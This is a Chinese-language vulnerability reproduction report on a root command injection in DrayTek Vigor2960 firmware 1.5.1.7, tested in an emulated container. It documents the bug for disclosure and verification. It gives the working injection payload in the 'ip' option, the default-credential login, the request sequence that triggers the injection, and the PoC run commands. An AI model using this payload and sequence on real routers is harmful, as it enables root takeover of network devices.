# VULN-settable-opts-sed-eval —— DrayTek Vigor2960 1.5.1.7 `set_table` 的 `options[]` 值零过滤 → `/etc/init.d/ipbindmacs` 第 49 行 `eval sed` 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=set_table`（handler vaddr 0x26aa0）。`config`/`table`/`sectiontype`/`presection` 走 0xbde0 uciname 白名单，但 `options[]` 值经 0x15664 直接 `uci_set`（0xa2c0），零过滤
- 触发机理：同一请求之后 `/bin/config_apply ipbindmacs` → `/etc/init.d/ipbindmacs apply()`；当 `ipbindmacs.ipbind_mac_mode.ipbind_mac_mode != 0` 且本次修改的是 ipmac profile 时进入 `mod_apply()`（第 49 行）：
  `eval sed -i 's/^$old_ip $old_mac/$ip $mac/g' /etc/ethers`
  `$ip` 来自配置值，直接插进 sed 脚本的**单引号内**，整行又交给 `eval`；值里的一个单引号结束引号段，后续文本被当 shell 命令执行（CGI 在 chroot 内以 root 运行）
- 可观察现象（纯 HTTP，3 个 set_table 请求即触发）：
  - 前置 1：`set_table` modify `ipbindmacs.ipbindmac_mode.ipbindmac_mode=1` → HTTP 200 `status 0`
  - 前置 2：`set_table` add `ipbindmacs.<name>`（type `ipmac`，ip=`10.99.0.4`，mac=`00:11:22:33:44:55`）→ `status 0`
  - 对照组：modify 该 section 的 `ip=10.99.0.5` → `status 0`，`/etc/ethers` 被良性 sed 正常改写（出现 `10.99.0.5 00:11:22:33:44:55`），**无** marker
  - 上下文：触发 payload 不带会话 Cookie → HTTP 200 `{"response": {"status": -10, ...}}`（权限门先拒）
  - 触发：modify `ip=1.2.3.4' /etc/ethers; id>/tmp/<marker>; echo '` → `status 0`，容器内 `/tmp/<marker>`（宿主 `/fw/tmp/<marker>`）= `uid=0(root) gid=0(root)`
  - 存储值：`chroot /fw /sbin/uci get ipbindmacs.<name>.ip` 原样返回该 payload
- 证据（本目录）：
  - `evidence/VULN-settable-opts-sed-eval.pcap` —— 111 帧真实 dumpcap 抓包（sha256 `82f982864c6a26049cd1ade4130c8a52a2da765b3787c2b25d3a9e82b366ca4a`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-settable-opts-sed-eval.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（出厂默认口令 `admin/admin`，仅本地仿真环境使用）；同一 payload 无会话返回 `status -10`
- 需要 `ipbindmacs.ipbind_mac_mode.ipbind_mac_mode != 0`（出厂为 0）以及一个 ipbindmacs 的 ipmac profile 处于修改状态：均可在触发前用两次 `set_table` 同一通道准备（PoC 自备，幂等：section 名由 nonce 派生）
- 需要 `docker exec` 读回 marker（固件 chroot 的 `/tmp` = 容器 `/fw/tmp`）
- 触发值只跑 `id`（重定向进 marker），未做破坏性操作；触发的 sed 命令在注入闭引号后只执行到 `s/.../1.2.3.4`，会顺带改 `/etc/ethers` 中匹配行（无副作用风险）
- 明确规定不覆盖：真机；`/etc/init.d/ipbindmacs` 第 59 行 `del_apply` 的同类 `eval sed`（静态同理，本次未动态触发）；第 10 行 `eval $(uci mshow ...)`（见 `VULN-settable-opts-mshow-eval`）

## 3. 复现环境

- 固件：`Vigor2960 1.5.1.7`（revision 8229）UBIFS rootfs 解包到镜像 `/fw`；ARM 32-bit EABI4 LSB（glibc 2.7）
- 容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；`/etc/config` → `/etc/persistence/config`
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（**本次验证实例**：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`）；验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
timeout 90 bash -c 'until curl -s --noproxy "*" -o /dev/null -w "%{http_code}" \
  http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done'
cd "$PROJ"
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
  poc/vuln-settable-opts-sed-eval.py --target http://127.0.0.1:18096 \
  --cve VULN-settable-opts-sed-eval --project "$PROJ" \
  --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 单独试跑：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-settable-opts-sed-eval.py --target http://127.0.0.1:18096`。

本次生成该 PCAP 的实例：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`（`evidence/MAP.tsv` 可查）。PoC 每次运行用 nonce 派生 section 名与 marker 名，可重复执行。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-settable-opts-sed-eval.pcap`，111 帧，sha256 `82f982864c6a26049cd1ade4130c8a52a2da765b3787c2b25d3a9e82b366ca4a`
- 本次运行 nonce：`RV-21682c4afddfa07b3f24dda5`（见 `MANIFEST.json`；PCAP 原始字节可检索），`verified_at` `2026-12-22T04:15:54Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18124`，started_at=`2026-12-22T04:08:11Z`，stopped_at=`2026-12-22T04:08:25Z`，tag=`rv-VULN-settable-opts-sed-eval-1797912491-2499016`
- 复核：`capinfos evidence/VULN-settable-opts-sed-eval.pcap`；`grep -a 'RV-21682c4afddfa07b3f24dda5' evidence/VULN-settable-opts-sed-eval.pcap`
- 逐流摘要（共 7 个 POST / 7 个响应；全部请求带 `X-Repro-Nonce` 头）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 `disable` |
| 22 | `action=login`（`admin/admin` 的 base64） | 26 | 200 `admin` + `SESSION_ID_VIGOR` |
| 36 | `set_table` modify `ipbindmacs.ipbindmac_mode`（type `ipbindmac_mode`）`ipbindmac_mode=1`（前置，context） | 42 | 200 `status 0` |
| 52 | `set_table` add `ipbindmacs.rv4sRV21682c4a`（type `ipmac`）`ip=10.99.0.4, mac=00:11:22:33:44:55`（前置，context） | 58 | 200 `status 0` |
| 68 | `set_table` modify 同 section `ip=10.99.0.5`（**良性对照**） | 74 | 200 `status 0` |
| 85 | 同 section `ip=1.2.3.4' /etc/ethers; id>/tmp/rv4sed_RV21682c4a_m; echo '`，**无**会话（上下文） | 91 | 200 `status -10` |
| 101 | 同 payload，带管理员会话（**触发**） | 107 | 200 `status 0` |

### 5.2 关键响应 / 容器观测

- 帧 101→107 之后：`/fw/tmp/rv4sed_RV21682c4a_m` = `uid=0(root) gid=0(root)\n`（24 字节）
- 帧 68→74 良性对照后：`/etc/ethers` 出现 `10.99.0.5 00:11:22:33:44:55`（说明 `mod_apply` 确实跑了良性 sed），但 **marker 不存在**
- 无会话上下文帧 85→91：`{"response": {"status": -10,...}}`，未写入，marker 不存在
- 存储值：`chroot /fw /sbin/uci get ipbindmacs.rv4sRV21682c4a.ip` → `1.2.3.4' /etc/ethers; id>/tmp/rv4sed_RV21682c4a_m; echo '`（原样未过滤）
- 每次请求都带 `X-Repro-Nonce: RV-21682c4afddfa07b3f24dda5`，该值也出现在 marker 路径与文件名里

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `SESSION_ID_VIGOR` | 200 `admin` |
| 前置 | modify `ipbindmac_mode=1`；add ipmac profile | `status 0` | 200 `status 0` |
| 对照 | modify `ip=10.99.0.5` | 良性 sed 改写 `/etc/ethers`，无 marker | `status 0`，`/etc/ethers` 有 `10.99.0.5 00:11:22:33:44:55`，无 marker |
| 上下文 | 触发 payload 无 Cookie | `status -10`，无 marker | 200 `status -10`，无 marker |
| 触发 | modify `ip=1.2.3.4' /etc/ethers; id>/tmp/<m>; echo '` | `eval` 执行 `id`，marker=root | 200 `status 0`，marker `uid=0(root) gid=0(root)` |
| 存储 | `uci get ...ip` | 原样返回 payload | 原样返回 |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露
- 只动态验证了 `mod_apply`（第 49 行）；`del_apply`（第 59 行，delete 路径的同类 `eval sed`）静态同理但**未动态触发**；`/etc/init.d/ipbindmacs` 第 10 行 `eval $(uci mshow ...)` 见 `VULN-settable-opts-mshow-eval`
- 触发 payload 用了 `1.2.3.4' /etc/ethers; ... ; echo '` 形式：注入闭引号会让 sed 只执行 `s/^.../1.2.3.4`（改 `/etc/ethers` 中匹配行），随后 `id` 执行；未进一步利用
- 只在 `ipbindmacs` 一个配置文件上验证；其它 config 的 `eval sed`/`eval` 消费点未逐一动态测试
- 注入只执行 `id`（写 marker），未做持久化/横向利用
- hunt 阶段证据在 `../draytek_vigor2960_1.5.1.7_hunt8/hunt/findings/VULN-settable-opts-sed-eval.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `set_table` handler 0x26aa0、写循环 0x18648、options 分支 0x18814/0x1886c → 0x15664 → `uci_set` 0xa2c0、hook 0x17758（`/bin/config_apply`）；rootfs 脚本 `/etc/init.d/ipbindmacs` 第 49 行（`mod_apply`，另第 59 行 `del_apply` 静态同类）
- 同一根因的其它 sink：`VULN-settable-opts-mshow-eval`、`VULN-ipsecpolicy-ucishow-eval`
- 相关历史公告（不同版本）：CVE-2026-129452、CVE-2026-113389（Vigor2960 1.5.1.6 `set_table`，NVD 称 1.5.1.7 修复）
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
